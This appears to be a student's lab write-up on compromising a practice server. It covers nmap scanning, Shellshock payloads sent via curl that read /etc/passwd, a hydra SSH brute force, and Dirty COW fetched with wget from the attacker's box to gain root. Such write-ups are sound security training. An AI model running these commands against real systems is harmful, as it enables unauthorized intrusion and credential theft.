## Exploiting cupcake.shire.local

### Active recon

* Before doing any exploitation of the system I did some active recon starting with a Nmap scan.
 * `nmap 10.0.5.23 -sV -F`
 * `-F` scans the top 100 popular ports and `-sV` does a version scan on any open ports that are detected
 * This scan revealed that cupcake was running Apache 2.2.15 and OpenSSH 5.3 this also revealed that it was a CentOS system.
* By knowing the Apache version I was able to go to rpm.pbone.net and find the Apache version and find that cupcake was likely running CentOS 6.
* I also navigated to http://10.0.5.23 since I know Apache is running.
  * This revealed that the webserver was using cgi-bin which is vulnerable to ShellShocked vulnerability
* While doing this we also learned about nmaptocsv which is a python command that can turn a nmap output into a csv format and can then be turned into a spreadsheet.
  * I ran the following nmap scan `nmap -Pn -sV --top-ports=50 -oG 10.0.5.23.txt 10.0.5.23` This output the nmap results to 10.0.5.23.txt in a greppable format
  * Finally, I ran `nmaptocsv -i 10.0.5.23.txt -d ","` This used the text file as the input and a comma as the delimiter.
  * This output the nmap results in a csv format that can then be placed into a spreadsheet for sorting and easier visibility

### Vulnerablity Detection

* We can also use nmap to confirm a vulnerability. I did this using the following command
  * nmap 10.0.5.23 -p 80 --script=http-shellshock --script-args uri=/cgi-bin/status
  * This scan uses an integrated nmap script to check to see if the target is vulnerable to said exploit. The uri is the path to the webpage that is using cgi-bin scripts

### Remote command execution vulnerability

* Using Curl we can really start to explore this vulnerability and run some commands through HTTP requests and get responses from the server. I accomplished this using the command below
  * `curl -H 'User-Agent: () { :; }; echo ; echo ; /bin/cat /proc/version' bash -s'' http://10.0.5.23/cgi-bin/status`
  * Using this command we are able to run `cat /proc/version` on the target system. This particular command tells us the version of the kernel which is useful for finding more vulnerabilities.
  * `curl -H 'User-Agent: () { :; }; echo ; echo ; /bin/cat /etc/passwd' bash -s'' http://10.0.5.23/cgi-bin/status`
    * Again, using basically the same command the server responds with the entire etc/passwd file. With this, we can see usernames of the server.

  * `curl -H 'User-Agent: () { :; }; echo ; echo ; /sbin/ifconfig' bash -s'' http://10.0.5.23/cgi-bin/status`
  * With a slight adjustment we are able to run ifconfig. Not the difference, here we used /sbin/ifconfig. Depending on the location of the binary file of a command there are a couple of locations you may need to try. These inclue `/sbin/` `/bin/` `/usr/bin/` and potentially some more.

### Using the foothold to gain access
* Now that we have the contents of /etc/passwd from the server we can attempt to gain ssh access to the server.
* The final username in the /etc/passwd list was a user named "samwise" this was going to be our user of interest.
* Kali come equipped with a password list with a ton of passwords using `zcat /usr/share/wordlists/rockyou.txt.gz` we can view this list.
 * To get some potential passwords for SSH access to the server I grabbed some passwords from this list using `zcat /usr/share/wordlists/rockyou.txt.gz | grep -i samwise >> passlist.txt`
    * This gives us a list of passwords that contain samwise and exports them to passlist.txt
* With this potential password list we can try them using brute force. Doing this manually would take quite a while which is why we can use hydra to do it for us.
  * We can run `hydra -l samwise -P passlist.txt 10.0.5.23 -t 4 ssh`
    * This command will attempt to ssh into the server as user samwise using every password from the list. Once there is a match hydra will list the username and password. 
We can then use these credentials to ssh into the server

### Exploiting the kernel to gain root access

* To start off, we want to find some local exploits to gain root access. We can find some exploits for the server by searching for them using searchsploit in Kali.
* Running `searchsploit Linux Kernel 2.6` in the Kali command line we can see a list of potential exploits we could use on the server.
* We are going to use dirty cow to gain root access on the server. This vulnerability modifies /etc/passwd and this will give us root access on the system.
* Now that we see the drity cow exploit on the list we want to copy the code to use looking at the list we can see the file name on the right. We can copy the file over using the following command `searchsploit -m 40839`
* Now, this code needs to be compiled so we can check if the server has the proper tools to compile it by running `gcc -v` If this returns an error then it doesn't have the tools to compile. However, in this case, cupcake does have gcc on it.
* Now we have the file on our system, we now want to get it onto the server. We can accomplish this using http and wget.
* On the Kali box run `python3 -m http.server 8086` This could be any port number at the end.
  * Now we essentially have a web server running on our Kali system and we can use wget on the server to download the code.
* On cupcake run `wget kali.ip.address:8086/40839.c`
  * This will download the cow code from the kali system onto cupcake.
* From here we can run `gcc 40839.c -o cow` on cupcake to compile the code. -o will make the output name cow and gcc is the command used to compile the file.
* We get an error here however, the command below can be run to properly compile the file
  * `gcc 40839.c -o cow -lpthread -lcrypt`
    * This calls the pthread and crypt libraries so that the compiling can complete.
* Now that the code is compiled we can execute the exploit.
* `./cow` will run our exploit and we will be prompted for a password for the new user, once a password is input the code does it's thing.
* If successful, it will show the new user's username and password. We can then login as that user. `su - firefart`
* Once logged in we have root access on cupcake with our new user "firefart"

## Reflection
* A couple of things I would like to look at a little more
  * Other Nmap scripts that are available for determining if a system is vulnerable to a certain attack
  * Look into other functionality of hydra. What other services is it good for other than ssh?
  * Take a closer look at the code for the cow exploit, and research how it actually works